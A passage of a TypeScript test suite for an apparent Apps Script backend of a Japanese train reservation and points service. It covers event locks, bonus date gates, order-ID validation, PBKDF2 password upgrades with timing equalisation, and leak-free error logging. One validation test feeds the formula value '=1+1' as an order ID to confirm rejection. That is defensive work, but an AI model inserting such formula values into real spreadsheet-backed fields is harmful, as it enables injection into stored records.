    expect(join()).toMatchObject({ status: 'error', code: 'event_locked' });
    cache = {}; // 10分たった
    expect(join().status).toBe('success');
    expect(cache['event_tare_join_M1']).toBeUndefined();
  });

  it('記録ずみの会員は、回数に関係なく、時刻を読める', () => {
    join();
    cache['event_tare_join_M1'] = '9';
    lockFails = true;
    expect(join()).toMatchObject({ status: 'success', added: false });
  });

  it('止まっているときは、ロックを待たずに断る。ロックを取れないときは、混み合っていると返す', () => {
    cache['event_tare_join_M1'] = '5';
    lockFails = true;
    expect(join()).toMatchObject({ code: 'event_locked' });
    cache = {};
    expect(join()).toMatchObject({ status: 'error', code: 'event_busy' });
    expect(joinRows.length).toBe(1);
  });

  it('ポイント・名札には関係しない(台帳に触れない)', () => {
    put('welcome', 'welcome', 100);
    const before = rows.length;
    join();
    expect(rows.length).toBe(before);
  });

  it('アカウントのデータに、参加の時刻(eventTareJoinedAt)が入る。未参加は null', () => {
    const build = () => gas.buildAccountData('M1', { keys: {}, rows: [] }, { codes: [] }, { stage: 1, stamps: [], cleared: false });
    expect(build().eventTareJoinedAt).toBeNull();
    join();
    expect(build().eventTareJoinedAt).toBe(now);
  });

  it('退会(アカウント削除)で、その会員の行が消える。ほかの会員は残る', () => {
    joinRows.push(['M2', 'tare', 999, 'x']);
    join();
    gas.getDataSpreadsheet = () => ({ getSheetByName: (n: string) => (n === 'イベント参加' ? joinSheet() : null) });
    gas.deleteCloudAccountData('M1');
    expect(joinRows.map((r) => r[0])).toEqual(['会員ID', 'M2']);
  });

  it('doPost の joinEventTare は、ログイン証だけを受け取る', () => {
    gas.ContentService = {};
    const out = gas.doPost({ postData: { contents: JSON.stringify({ action: 'joinEventTare', sessionToken: 'ok', joinedAt: 1, memberId: 'M9' }) } });
    expect(out).toMatchObject({ status: 'success', joinedAt: now });
    expect(joinRows[1][0]).toBe('M1');
  });
});

// ---- 公開記念ボーナス(launch2)の日付の門: 公開(2026-11-01 0:00)より前は、受け取れない ----
describe('公開記念ボーナス(launch2)の日付の門', () => {
  const jst = (s: string) => Date.parse(s + '+09:00');
  let now: number;
  let props: Record<string, string>;
  const invalid = { status: 'error', message: '報酬の内容が正しくありません。' };

  beforeEach(() => {
    now = jst('2026-10-31T23:59:59');
    props = {};
    gas.nowMs = () => now;
    gas.PropertiesService = { getScriptProperties: () => ({ getProperty: (k: string) => props[k] ?? '' }) };
    put('welcome', 'welcome', 100);
  });

  const earn = (id: string) => gas.handleEarnEventReward('ok', id);
  const memberRows = () => rows.slice(1).filter((r) => r[1] === 'M1');

  it('公開前は、断る(ない報酬の番号と、同じ返事。公開前だと、漏らさない)。台帳には何も書かない', () => {
    expect(earn('launch2')).toEqual(invalid);
    expect(earn('no-such-reward')).toEqual(invalid);
    expect(memberRows().length).toBe(1);
  });

  it('2026-11-01 0:00(日本時間)ちょうどから、300pt付く。額は、サーバーの定数', () => {
    now = jst('2026-11-01T00:00:00');
    expect(earn('launch2')).toMatchObject({ status: 'success', added: true, points: 300, balance: 400 });
    expect(memberRows().pop()?.slice(2, 5)).toEqual(['event', 'event:launch2', 300]);
  });

  it('公開後も、1回だけ(2回目は、何も付かない)', () => {
    now = jst('2026-11-01T09:00:00');
    earn('launch2');
    expect(earn('launch2')).toMatchObject({ status: 'success', added: false, points: 0, balance: 400 });
    expect(memberRows().filter((r) => r[3] === 'event:launch2').length).toBe(1);
  });

  it('終わりの日は、サーバーでは見ない(決まりのとおり。画面だけで区切る)', () => {
    now = jst('2026-12-31T12:00:00');
    expect(earn('launch2')).toMatchObject({ status: 'success', added: true, points: 300 });
  });

  it('スクリプトプロパティ EVENT_TARE_START_MS で、開始を前にずらせる(公開前の動作確認用)', () => {
    now = jst('2026-10-30T12:00:00');
    expect(earn('launch2')).toEqual(invalid);
    props.EVENT_TARE_START_MS = String(jst('2026-10-30T00:00:00'));
    expect(earn('launch2')).toMatchObject({ status: 'success', points: 300 });
  });

  it('ほかの報酬(ミステリーの各幕・制覇)は、公開前でも、これまでどおり受け取れる', () => {
    expect(earn('stage1')).toMatchObject({ status: 'success', added: true, points: 150 });
    expect(earn('mashin')).toMatchObject({ status: 'success', added: true, points: 300 });
    expect(earn('tare')).toEqual(invalid); // イベントのごほうびは、別の API(claimEventTare)だけ
  });

  it('端末の申告(eventRewards)でも、公開前は、公開記念ボーナスを受け取れない・印も付けない', () => {
    const ledger = () => ({ sheet: { appendRow: (r: unknown[]) => void rows.push(r) }, rows: [] as unknown[], keys: {} as Record<string, unknown> });
    let l = ledger();
    gas.mergeLocalClaims(l, 'M1', { eventRewards: ['launch2', 'stage1'] });
    expect(Object.keys(l.keys)).toEqual(['event:stage1']);
    l = ledger();
    gas.ensureAccountInitialized(l, 'M1', { balance: 500, eventRewards: ['launch2', 'stage1'] });
    expect(Object.keys(l.keys).sort()).toEqual(['event:stage1', 'migration']);
  });

  it('端末の申告でも、公開後は、これまでどおり受け取れる', () => {
    now = jst('2026-11-01T00:00:00');
    const l = { sheet: { appendRow: (r: unknown[]) => void rows.push(r) }, rows: [] as unknown[], keys: {} as Record<string, unknown> };
    gas.mergeLocalClaims(l, 'M1', { eventRewards: ['launch2'] });
    expect(Object.keys(l.keys)).toEqual(['event:launch2']);
  });
});

describe('履歴・マイレージの金額は、N-POINT で払った分を足し戻す(readMemberOrders・readMemberRides)', () => {
  const H = ['予約日時', '予約番号', 'LINE_USER_ID', '列車名', '号車', '座席番号', '席種', '乗車駅', '降車駅', '合計金額', 'ステータス', '会員ID', '予約日', '出発時刻', '到着時刻', '乗車日時', '初回登録日時', '明細'];
  let grid: unknown[][];
  const row = (id: string, total: number, detail: unknown, status = '予約済み', member = 'M1') => [
    '2026/10/01 08:00:00', id, '', '特急めぐり 15号', 1, '1A', '指定席', '東京駅', '土浦駅', total, status, member, '2026-10-01', '10:05', '11:00', '', '', detail === null ? '' : JSON.stringify(detail),
  ];

  beforeEach(() => {
    grid = [[...H]];
    const sheet = { getDataRange: () => ({ getValues: () => grid.map((r) => [...r]) }) };
    gas.getDataSpreadsheet = () => ({ getSheetByName: () => sheet });
  });

  it('特急券だけ: 全額をポイントで払っても、特急券の金額(払う前の額)が出る', () => {
    grid.push(row('EQ-1', 0, { items: [], itemDiscount: 0, pointsUsed: 3000 })); // 特急券 3000 を、全額 N-POINT で
    expect(gas.readMemberOrders('M1')[0].ticketPrice).toBe(3000);
    expect(gas.readMemberRides('M1')[0].totalPrice).toBe(3000);
  });

  it('特急券とデリバリー: ポイントで払った分を足し戻すと、特急券の金額になる(どちらに使っても同じ)', () => {
    // 特急券 3000 + デリバリー 1000(割引 100)− N-POINT 500 = 合計 3400
    grid.push(row('EQ-2', 3400, { items: [{ name: '弁当', quantity: 1, price: 1000 }], itemDiscount: 100, pointsUsed: 500 }));
    const o = gas.readMemberOrders('M1')[0];
    expect(o.ticketPrice).toBe(3000);
    expect(o.itemDiscount).toBe(100);
    // マイレージの記録は、払う前の、注文の合計(3900)
    expect(gas.readMemberRides('M1')[0].totalPrice).toBe(3900);
  });

  it('ポイントを使っていない予約・古い台帳(明細なし・壊れた明細)は、これまでどおり', () => {
    grid.push(row('EQ-3', 3000, { items: [], itemDiscount: 0 }));
    grid.push(row('EQ-4', 2500, null));
    grid.push(row('EQ-5', 2000, 'こわれた' as unknown));
    const orders = gas.readMemberOrders('M1');
    const byId = (id: string) => orders.find((o: { orderId: string }) => o.orderId === id);
    expect(byId('EQ-3').ticketPrice).toBe(3000);
    expect(byId('EQ-4').ticketPrice).toBe(2500);
    const rides = gas.readMemberRides('M1');
    expect(rides.find((r: { orderId: string }) => r.orderId === 'EQ-4').totalPrice).toBe(2500);
    expect(rides.find((r: { orderId: string }) => r.orderId === 'EQ-3').totalPrice).toBe(3000);
  });

  it('取り消した予約も、特急券の金額に足し戻す(ポイントは戻らないが、金額の表示は、払う前の額)。マイレージには入らない', () => {
    grid.push(row('EQ-6', 0, { items: [], itemDiscount: 0, pointsUsed: 1200 }, 'キャンセル'));
    expect(gas.readMemberOrders('M1')[0]).toMatchObject({ ticketPrice: 1200, result: 'cancelled' });
    expect(gas.readMemberRides('M1')).toEqual([]);
  });

  it('ほかの会員の予約は、混ざらない', () => {
    grid.push(row('EQ-7', 0, { items: [], itemDiscount: 0, pointsUsed: 900 }, '予約済み', 'M2'));
    expect(gas.readMemberOrders('M1')).toEqual([]);
  });
});

describe('予約番号の新しい形(EQ- + 12文字)と、古い形(EQ- + 5桁)が、サーバーの検証を通る', () => {
  it('新しい番号: 形・長さ・読み間違えやすい文字を使わない・サーバーの検証(予約番号・QRのトークン・支払い番号)を通る', () => {
    const tokenPattern: RegExp = vm.runInContext('TICKET_TOKEN_PATTERN', gas as vm.Context);
    for (let i = 0; i < 200; i++) {
      const id = newOrderId();
      expect(id).toMatch(new RegExp(`^EQ-[A-HJ-NP-Z2-9]{${ORDER_ID_RANDOM_LENGTH}}$`));
      expect(ORDER_ID_PATTERN.test(id)).toBe(true);
      expect(tokenPattern.test(`${id}.AbCdEfGhIjKl`)).toBe(true); // QR乗車券のトークン
      expect(`${id}-D${Date.now().toString(36)}`.length).toBeLessThanOrEqual(40); // デリバリーの支払い番号
    }
  });

  it('ポイントを使う(spendPoints)の検証: 新しい番号も、古い番号も、デリバリーの支払い番号も通る', () => {
    put('welcome', 'welcome', 10000);
    const fresh = newOrderId();
    expect(gas.handleSpendPoints('ok', fresh, 100, 't')).toMatchObject({ status: 'success', spent: 100 });
    expect(gas.handleSpendPoints('ok', `${fresh}-D${Date.now().toString(36)}`, 100, 't')).toMatchObject({ status: 'success', spent: 100 });
    expect(gas.handleSpendPoints('ok', 'EQ-12345', 100, 't')).toMatchObject({ status: 'success', spent: 100 }); // 古い形
    expect(gas.handleSpendPoints('ok', 'EQ-12345', 100, 't')).toMatchObject({ status: 'success', spent: 100, added: false }); // 同じ番号は1回だけ
    expect(gas.handleSpendPoints('ok', 'EQ-12345.x', 100, 't').status).toBe('error'); // 検証は、これまでどおり厳しい
  });

  it('予約の登録(createReservation)の検証を通る(新しい番号・古い番号)。形の悪い番号は断る', () => {
    gas.verifySessionToken = () => 'M1';
    gas.findMemberById = () => ({ memberId: 'M1', lineUserId: '' });
    gas.checkOrderLimits = () => null;
    gas.LockService = { getScriptLock: () => ({ waitLock: () => { throw new Error('busy'); }, releaseLock: () => undefined }) };
    const order = (orderId: string) => ({ orderId, trainName: '特急めぐり 15号', carNo: 1, seatNo: '1A', seatType: '指定席', totalPrice: 3000, reservedDate: '2026-11-01', departureTime: '10:05', arrivalTime: '12:00' });
    // 検証を通ると、ロックの取得(わざと失敗させた)まで進んで、「混み合っています」になる。検証で断られると、「予約内容が正しくありません」
    for (const id of [newOrderId(), 'EQ-12345', 'EQ-84920']) {
      expect(gas.handleCreateReservation('t', order(id), false).message, id).toContain('混み合っています');
    }
    for (const id of ['', 'AB', 'EQ_123', 'EQ-' + 'A'.repeat(40), '=1+1']) {
      expect(gas.handleCreateReservation('t', order(id), false).message, id).toContain('予約内容が正しくありません');
    }
  });
});

describe('予約番号の重なりにくさ', () => {
  it('2万件つくっても、1つも重ならない(5桁の数字なら、重なる確率が高かった)', () => {
    const seen = new Set<string>();
    for (let i = 0; i < 20000; i++) seen.add(newOrderId());
    expect(seen.size).toBe(20000);
    // 前の作り方(5桁)なら、2万件で、ほぼ確実に重なる
    const old = new Set<string>();
    for (let i = 0; i < 20000; i++) old.add(`EQ-${Math.floor(10000 + Math.random() * 90000)}`);
    expect(old.size).toBeLessThan(20000);
  });

  it('文字が、かたよらない(32種類が、ほぼ同じ回数)', () => {
    const count = new Map<string, number>();
    for (let i = 0; i < 4000; i++) for (const ch of newOrderId().slice(3)) count.set(ch, (count.get(ch) ?? 0) + 1);
    expect(count.size).toBe(32);
    const mean = (4000 * ORDER_ID_RANDOM_LENGTH) / 32;
    for (const v of count.values()) expect(Math.abs(v - mean) / mean).toBeLessThan(0.15);
  });
});

// ---- パスワードの保存方式: PBKDF2-HMAC-SHA256(v2)。古い方式(SHA-256を1回)は、ログイン成功で保存し直す ----
describe('パスワードの保存方式(v2)', () => {
  const HEAD = ['登録日時', 'メールアドレス', '会員ID', '表示名', 'パスワードソルト', 'パスワードハッシュ', 'ランク', '入会日', 'LINE_USER_ID'];
  const PW = 'Abcd1!ef';
  const EMAIL = 'taro@example.com';
  let grid: unknown[][];
  let cache: Record<string, string>;
  let props: Record<string, string>;
  let lockHeld: boolean;
  let lockFails: boolean;
  let hashCalls: Array<{ held: boolean; iterations: number }>;

  const legacyHash = (pw: string, salt: string) => crypto.createHash('sha256').update(pw + ':' + salt, 'utf8').digest('hex');
  const pbkdf2 = (pw: string, salt: string, n: number) =>
    crypto.pbkdf2Sync(Buffer.from(pw, 'utf8'), Buffer.from(salt, 'utf8'), n, 32, 'sha256').toString('hex');
  const stored = () => ({ salt: String(grid[1][4]), hash: String(grid[1][5]) });
  const login = (pw: unknown = PW) => gas.handleLogin(EMAIL, pw);
  const addMember = (salt: string, hash: string) => grid.push(['t', EMAIL, 'NZ-1', '太郎', salt, hash, 'レギュラー', '2026-10-01', '']);

  beforeEach(() => {
    grid = [[...HEAD]];
    cache = {};
    props = {};
    lockHeld = false;
    lockFails = false;
    hashCalls = [];
    const sheet = {
      getDataRange: () => ({ getValues: () => grid.map((r) => [...r]) }),
      appendRow: (r: unknown[]) => void grid.push([...r]),
      getRange: (row: number, col: number) => ({ setValue: (v: unknown) => void (grid[row - 1][col - 1] = v) }),
    };
    gas.getDataSpreadsheet = () => ({ getSheetByName: (n: string) => (n === '会員台帳' ? sheet : null) });
    gas.getOrCreateMembersSheet = () => sheet;
    gas.CacheService = {
      getScriptCache: () => ({
        get: (k: string) => cache[k] ?? null,
        put: (k: string, v: string) => void (cache[k] = v),
        remove: (k: string) => void Reflect.deleteProperty(cache, k),
      }),
    };
    gas.LockService = {
      getScriptLock: () => ({
        waitLock: () => {
          if (lockFails) throw new Error('busy');
          lockHeld = true;
        },
        releaseLock: () => void (lockHeld = false),
      }),
    };
    gas.PropertiesService = { getScriptProperties: () => ({ getProperty: (k: string) => props[k] ?? '' }) };
    let uuid = 0;
    gas.Utilities = {
      ...gas.Utilities,
      getUuid: () => 'salt-' + ++uuid,
      DigestAlgorithm: { SHA_256: 'sha256' },
      Charset: { UTF_8: 'utf8' },
      computeDigest: (_a: string, input: string) =>
        Array.from(crypto.createHash('sha256').update(input, 'utf8').digest()).map((b) => (b > 127 ? b - 256 : b)),
    };
    gas.loginFailureKey = (email: string) => 'fail:' + email;
    gas.createSessionToken = (id: string) => 'tok-' + id;
    // 回数は軽くして、計算が、ロックの外で行われることを見張る
    props.PASSWORD_HASH_ITERATIONS = '10000';
    const real = vm.runInContext('pbkdf2Sha256Hex', gas) as (p: string, s: string, n: number) => string;
    gas.pbkdf2Sha256Hex = (pw: string, salt: string, n: number) => {
      hashCalls.push({ held: lockHeld, iterations: n });
      return real(pw, salt, n);
    };
  });

  it('PBKDF2-HMAC-SHA256 の計算が、標準の実装と一致する(短い・長い鍵・日本語・空・回数1・2・多数)', () => {
    const cases: Array<[string, string, number]> = [
      ['Abcd1!ef', 'salt-1', 1],
      ['Abcd1!ef', 'salt-1', 2],
      ['p'.repeat(100) + 'Aa1!', 'salt', 1000],
      ['日本語のパスワードAa1!', 'ソルト', 777],
      ['', 'x', 3],
      ['a'.repeat(64), 's', 5],
      ['a'.repeat(65), 's', 5],
      ['x'.repeat(128), 'long-salt-' + 'y'.repeat(100), 10],
    ];
    const real = vm.runInContext('pbkdf2Sha256Hex', gas) as (p: string, s: string, n: number) => string;
    cases.forEach(([p, s, n]) => expect(real(p, s, n), `${p.length}/${s.length}/${n}`).toBe(pbkdf2(p, s, n)));
  });

  it('保存する文字は v2$回数$ハッシュ。印つきかを見分けられる', () => {
    expect(gas.hashPasswordV2(PW, 'salt-x', 10000)).toBe('v2$10000$' + pbkdf2(PW, 'salt-x', 10000));
    const hex = 'a'.repeat(64);
    expect(gas.isPasswordHashV2(`v2$100000$${hex}`)).toBe(true);
    ['', hex, 'v1$1000$' + hex, 'v2$$' + hex, 'v2$100000$' + 'a'.repeat(63), 'v2$100000$' + 'A'.repeat(64), 'v2$10x$' + hex, legacyHash(PW, 's')].forEach((v) =>
      expect(gas.isPasswordHashV2(v), v).toBe(false)
    );
  });

  it('回数: 既定は10万回。スクリプトプロパティで、1万〜100万回の整数だけ変えられる', () => {
    props = {};
    expect(gas.currentPasswordIterations()).toBe(100000);
    props.PASSWORD_HASH_ITERATIONS = '300000';
    expect(gas.currentPasswordIterations()).toBe(300000);
    ['9999', '1000001', '1.5', 'abc', '-5', '0'].forEach((v) => {
      props.PASSWORD_HASH_ITERATIONS = v;
      expect(gas.currentPasswordIterations(), v).toBe(100000);
    });
  });

  const register = () => {
    cache['line_otp_ABC234'] = JSON.stringify({ code: '123456', lineUserId: 'U1' });
    return gas.handleVerifyLineAndRegister(EMAIL, PW, 'ABC234', '123456', undefined);
  };

  it('新しい登録は、新しい方式で保存される(会員ごとのソルト)。そのままログインできて、違うパスワードは通らない', () => {
    expect(register().status).toBe('success');
    const { salt, hash } = stored();
    expect(hash).toBe('v2$10000$' + pbkdf2(PW, salt, 10000));
    expect(login().status).toBe('success');
    expect(login('Wrong1!x')).toMatchObject({ status: 'error' });
    expect(login(PW + 'x')).toMatchObject({ status: 'error' });
  });

  it('古い方式の会員は、そのままログインでき、成功したとき、新しい方式で保存し直される(次のログインも通る)', () => {
    addMember('old-salt', legacyHash(PW, 'old-salt'));
    expect(login().status).toBe('success');
    const { salt, hash } = stored();
    expect(salt).not.toBe('old-salt');
    expect(hash).toBe('v2$10000$' + pbkdf2(PW, salt, 10000));
    expect(login().status).toBe('success');
    expect(login('Wrong1!x')).toMatchObject({ status: 'error' });
  });

  it('すでにある会員は、8文字より短いパスワードでも、ログインできる(新規登録のときだけ、8文字以上)', () => {
    addMember('old-salt', legacyHash('Ab1!ef', 'old-salt')); // 6文字(以前の決まりで作ったもの)
    expect(login('Ab1!ef').status).toBe('success');
    expect(stored().hash).toMatch(/^v2\$/);
    expect(login('Ab1!ef').status).toBe('success');
    grid.length = 1;
    cache = {};
    addMember('s2', 'v2$10000$' + pbkdf2('Ab1!efg', 's2', 10000)); // 7文字
    expect(login('Ab1!efg').status).toBe('success');
  });

  it('新しい登録は、8文字以上(7文字は断り、台帳に書かない。8文字は通る)', () => {
    cache['line_otp_ABC234'] = JSON.stringify({ code: '123456', lineUserId: 'U1' });
    const short = gas.handleVerifyLineAndRegister(EMAIL, 'Abc1!ef', 'ABC234', '123456', undefined);
    expect(short).toMatchObject({ status: 'error', message: 'パスワードは8文字以上で入力してください。' });
    expect(grid.length).toBe(1);
    expect(gas.handleVerifyLineAndRegister(EMAIL, 'Abc1!efg', 'ABC234', '123456', undefined).status).toBe('success');
  });

  it('古い方式の会員が間違えたときは、保存し直さない', () => {
    addMember('old-salt', legacyHash(PW, 'old-salt'));
    expect(login('Wrong1!x')).toMatchObject({ status: 'error' });
    expect(stored()).toEqual({ salt: 'old-salt', hash: legacyHash(PW, 'old-salt') });
  });

  it('保存し直しは、いまの保存が、確かめたときと同じときだけ書く(その間に変わっていたら、書かない)', () => {
    addMember('old-salt', legacyHash(PW, 'old-salt'));
    expect(gas.upgradeMemberPassword(EMAIL, 'ほかの保存', { salt: 's', hash: 'h' })).toBe(false);
    expect(stored().salt).toBe('old-salt');
    expect(gas.upgradeMemberPassword('nobody@example.com', legacyHash(PW, 'old-salt'), { salt: 's', hash: 'h' })).toBe(false);
  });

  it('保存し直しのロックを取れなくても、ログインは通る(次のログインで、やり直す)', () => {
    addMember('old-salt', legacyHash(PW, 'old-salt'));
    const origUpgrade = gas.upgradeMemberPassword;
    gas.upgradeMemberPassword = (...a: unknown[]) => {
      lockFails = true; // 保存し直しのときだけ、ロックを取れない
      try {
        return origUpgrade(...a);
      } finally {
        lockFails = false;
      }
    };
    expect(login().status).toBe('success');
    expect(stored().salt).toBe('old-salt');
    gas.upgradeMemberPassword = origUpgrade;
    expect(login().status).toBe('success');
    expect(stored().hash).toMatch(/^v2\$/);
  });

  it('ハッシュの計算は、ロックの外で行う(ログイン・失敗・存在しないメール・古い方式・登録)', () => {
    addMember('old-salt', legacyHash(PW, 'old-salt'));
    login();
    login('Wrong1!x');
    gas.handleLogin('nobody@example.com', PW);
    gas.handleDeleteAccount('nobody@example.com', PW);
    grid.length = 1;
    register();
    expect(hashCalls.length).toBeGreaterThanOrEqual(5);
    expect(hashCalls.every((c) => !c.held)).toBe(true);
  });

  it('存在しないメールでも、会員がいるときと同じ回数の計算をする(時間の差で、会員の有無が分からない)', () => {
    addMember('old-salt', legacyHash(PW, 'old-salt'));
    const count = (fn: () => unknown) => {
      hashCalls.length = 0;
      fn();
      return hashCalls.map((c) => c.iterations);
    };
    const none = count(() => gas.handleLogin('nobody@example.com', PW));
    const legacyBad = count(() => login('Wrong1!x'));
    const legacyOk = count(() => login());
    const v2Bad = count(() => login('Wrong1!x'));
    const v2Ok = count(() => login());
    expect(none).toEqual([10000]);
    [legacyBad, legacyOk, v2Bad, v2Ok].forEach((c) => expect(c).toEqual(none));
  });

  it('保存した回数で確かめる(あとで、回数を変えても、古い会員は、そのままログインできる)', () => {
    addMember('s1', 'v2$20000$' + pbkdf2(PW, 's1', 20000));
    props.PASSWORD_HASH_ITERATIONS = '50000';
    expect(login().status).toBe('success');
    expect(hashCalls.map((c) => c.iterations)).toEqual([20000]);
    expect(stored().hash).toBe('v2$20000$' + pbkdf2(PW, 's1', 20000));
  });

  it('保存した回数が範囲の外(書き換えられた・小さすぎる・大きすぎる)なら、長い計算をせずに断る', () => {
    ['v2$1$', 'v2$9999$', 'v2$1000001$', 'v2$99999999999$'].forEach((p, i) => {
      grid.length = 1;
      cache = {};
      addMember('s', p + 'a'.repeat(64));
      hashCalls.length = 0;
      expect(login(), String(i)).toMatchObject({ status: 'error' });
      expect(hashCalls.every((c) => c.iterations <= 10000)).toBe(true);
    });
  });

  it('アカウント削除の確認も、間違いは断る(会員の行は、そのまま)', () => {
    addMember('old-salt', legacyHash(PW, 'old-salt'));
    expect(gas.handleDeleteAccount(EMAIL, 'Wrong1!x')).toMatchObject({ status: 'error' });
    expect(grid.length).toBe(2);
  });

  it('パスワードを、ログに書かない(保存し直しが失敗したときも)', () => {
    const logs: string[] = [];
    gas.Logger = { log: (m: string) => void logs.push(String(m)) };
    addMember('old-salt', legacyHash(PW, 'old-salt'));
    gas.getOrCreateMembersSheet = () => {
      throw new Error('boom ' + PW);
    };
    expect(login().status).toBe('success');
    expect(logs.join('\n')).not.toContain(PW);
  });
});

// ---- 予期しない例外: 内部の文字(関数名・例外の文・スタック)を、利用者に返さない。原因は、個人情報を除いて、ログに残す ----
describe('予期しない例外の応答とログ', () => {
  const FIXED = 'うまく処理できませんでした。しばらくしてからもう一度お試しください。';
  const SECRET_PW = 'Sup3r-Secret!pw';
  const SECRET_MAIL = 'alice@example.com';
  const SECRET_TOKEN = 'NZ-1.99999999.abcdef';
  let logs: string[];

  beforeEach(() => {
    logs = [];
    gas.Logger = { log: (m: string) => void logs.push(String(m)) };
    gas.console = { log: (m: string) => void logs.push(String(m)), error: (m: string) => void logs.push(String(m)) };
    gas.ContentService = {};
  });

  const post = (body: unknown) => gas.doPost({ postData: { contents: typeof body === 'string' ? body : JSON.stringify(body) } });

  // 例外の文に、送られた値が入っている想定(メール・パスワード・ログイン証・内部の名前)
  const leaky = () => {
    const e = new TypeError(`Cannot read properties of undefined (reading 'passwordHash') for ${SECRET_MAIL} pw=${SECRET_PW} token=${SECRET_TOKEN}`);
    e.stack = `TypeError: Cannot read properties of undefined (reading 'passwordHash') for ${SECRET_MAIL}\n${SECRET_PW} second line of the message\n    at handleLogin (Code:1101:23)\n    at doPost (Code:100:14)`;
    return e;
  };

  const expectNoLeak = (text: string) => {
    ['TypeError', 'passwordHash', 'Cannot read', SECRET_MAIL, SECRET_PW, SECRET_TOKEN, 'handleLogin', 'Code:', 'undefined'].forEach((w) => expect(text, w).not.toContain(w));
  };

  it('各 action で例外が起きても、決まった短い文と code だけを返す(内部の文字を含めない)', () => {
    gas.handleLogin = () => {
      throw leaky();
    };
    const res = post({ action: 'login', email: SECRET_MAIL, password: SECRET_PW });
    expect(res).toEqual({ status: 'error', code: 'server_error', message: FIXED });
    expectNoLeak(JSON.stringify(res));
  });

  it('壊れた送信内容(JSON として読めない)でも、読めなかった文字を返さない', () => {
    const res = post(`{"action":"login","password":"${SECRET_PW}"`);
    expect(res).toEqual({ status: 'error', code: 'server_error', message: FIXED });
    expectNoLeak(JSON.stringify(res));
  });

  it('ほかの action(予約・ポイント・管理者・LINE の events)の例外も、同じ決まった文', () => {
    ['createReservation', 'cancelReservation', 'syncAccount', 'spendPoints', 'claimEventTare', 'joinEventTare', 'setDisruptions', 'verifyAdminToken'].forEach((a) => {
      const fn: Record<string, string> = {
        createReservation: 'handleCreateReservation', cancelReservation: 'handleCancelReservation', syncAccount: 'handleSyncAccount',
        spendPoints: 'handleSpendPoints', claimEventTare: 'handleClaimEventTare', joinEventTare: 'handleJoinEventTare',
        setDisruptions: 'handleSetDisruptions', verifyAdminToken: 'handleVerifyAdminToken',
      };
      gas[fn[a]] = () => {
        throw leaky();
      };
      expect(post({ action: a }), a).toEqual({ status: 'error', code: 'server_error', message: FIXED });
    });
    gas.handleLineMessage = () => {
      throw leaky();
    };
    expect(post({ events: [{ type: 'message', message: { type: 'text', text: 'x' }, source: { userId: 'U1' } }] })).toEqual({ status: 'error', code: 'server_error', message: FIXED });
  });

  it('決まった文は、アプリが「送り直す」と判断する文(混み合っています)を含まない', () => {
    expect(FIXED).not.toContain('混み合っています');
    gas.handleCreateReservation = () => {
      throw leaky();
    };
    const res = post({ action: 'createReservation' });
    expect(String(res.message)).not.toContain('混み合っています');
  });

  it('これまで利用者向けに返していた文は、変わらない(例外でないとき)', () => {
    expect(post({ action: 'login', email: 'nobody@example.com', password: 'x'.repeat(200) })).toEqual({
      status: 'error',
      message: 'メールアドレスまたはパスワードが正しくありません。',
    });
    expect(post({ action: 'no-such-action' })).toEqual({ status: 'ignored' });
    expect(post({ action: 'createReservation', sessionToken: 'bad', order: {} })).toMatchObject({ status: 'error', message: expect.stringContaining('ログインの有効期限') });
  });

  it('ログには、例外の種類と、コードの場所だけを残す(例外の文・送られた値・メール・パスワード・ログイン証は残さない)', () => {
    gas.handleLogin = () => {
      throw leaky();
    };
    post({ action: 'login', email: SECRET_MAIL, password: SECRET_PW });
    const log = logs.join('\n');
    expect(log).toContain('doPost: TypeError');
    expect(log).toContain('at handleLogin (Code:1101:23)');
    [SECRET_MAIL, SECRET_PW, SECRET_TOKEN, 'Cannot read', 'passwordHash', 'second line'].forEach((w) => expect(log, w).not.toContain(w));
  });

  it('壊れた送信内容のときも、ログに、送られた値を残さない', () => {
    post(`{"action":"login","email":"${SECRET_MAIL}","password":"${SECRET_PW}"`);
    const log = logs.join('\n');
    expect(log).toContain('doPost: ');
    [SECRET_MAIL, SECRET_PW].forEach((w) => expect(log, w).not.toContain(w));
  });

  it('例外でないものが投げられても(文字・null・変なもの)、決まった文で返し、ログのために失敗しない', () => {
    [null, undefined, 'plain string ' + SECRET_PW, 42, { name: { toString: () => { throw new Error('x'); } } }].forEach((thrown, i) => {
      gas.handleLogin = () => {
        throw thrown;
      };
      expect(post({ action: 'login' }), String(i)).toEqual({ status: 'error', code: 'server_error', message: FIXED });
    });
    expect(logs.join('\n')).not.toContain(SECRET_PW);
  });

  it('LINE への返信が失敗したときも、例外の文を、ログに残さない', () => {
    vm.runInContext("CONFIG.ACCESS_TOKEN = 'dummy-line-token-value'", gas);
    gas.UrlFetchApp = {
      fetch: () => {
        throw new Error(`Request failed for https://api.line.me returned ${SECRET_MAIL} ${SECRET_TOKEN}`);
      },
    };
    gas.replyToLine('reply-token', [{ type: 'text', text: 'x' }]);
    const log = logs.join('\n');
    expect(log).toContain('[LINE返信失敗]');
    [SECRET_MAIL, SECRET_TOKEN, 'Request failed'].forEach((w) => expect(log, w).not.toContain(w));
  });
});

// ---- ログイン証の有効期間(90日)。前の期間(14日・30日)で発行したものは、その期限まで有効 ----
describe('ログイン証の有効期間', () => {
  const DAY = 24 * 60 * 60 * 1000;
  const T0 = Date.parse('2026-11-12T12:00:00+09:00');
  let now: number;

  beforeEach(() => {
    now = T0;
    const props: Record<string, string> = {};
    gas.PropertiesService = { getScriptProperties: () => ({ getProperty: (k: string) => props[k] ?? '', setProperty: (k: string, v: string) => void (props[k] = v) }) };
    gas.Utilities = {
      ...gas.Utilities,
      getUuid: () => 'uuid-fixed',
      computeHmacSha256Signature: (payload: string, key: string) => Array.from(crypto.createHmac('sha256', key).update(payload).digest()).map((b) => (b > 127 ? b - 256 : b)),
      base64EncodeWebSafe: (bytes: number[]) => Buffer.from(bytes.map((b) => (b < 0 ? b + 256 : b))).toString('base64url'),
    };
    vm.runInContext('Date.now = function () { return globalThis.__now; }', gas);
    gas.__now = now;
  });
  const at = (ms: number) => void (gas.__now = ms);
  // 30日の期限で発行された、以前のログイン証
  const legacyToken = (memberId: string, issuedAt: number) => {
    const payload = `${memberId}.${issuedAt + 30 * DAY}`;
    return `${payload}.${gas.signSessionPayload(payload)}`;
  };

  // 本物の authMember・handleSyncAccount を使う世界(会員の台帳と同期の中身は、作りもの)
  const syncWorld = () => {
    const g: Gas = { Logger: { log: () => undefined }, LockService: gas.LockService, Utilities: gas.Utilities, ContentService: {}, PropertiesService: gas.PropertiesService };
    vm.createContext(g);
    vm.runInContext(source, g);
    vm.runInContext('Date.now = function () { return globalThis.__now; }', g);
    g.__now = gas.__now;
    Object.assign(g, {
      createJsonResponse: (d: unknown) => d,
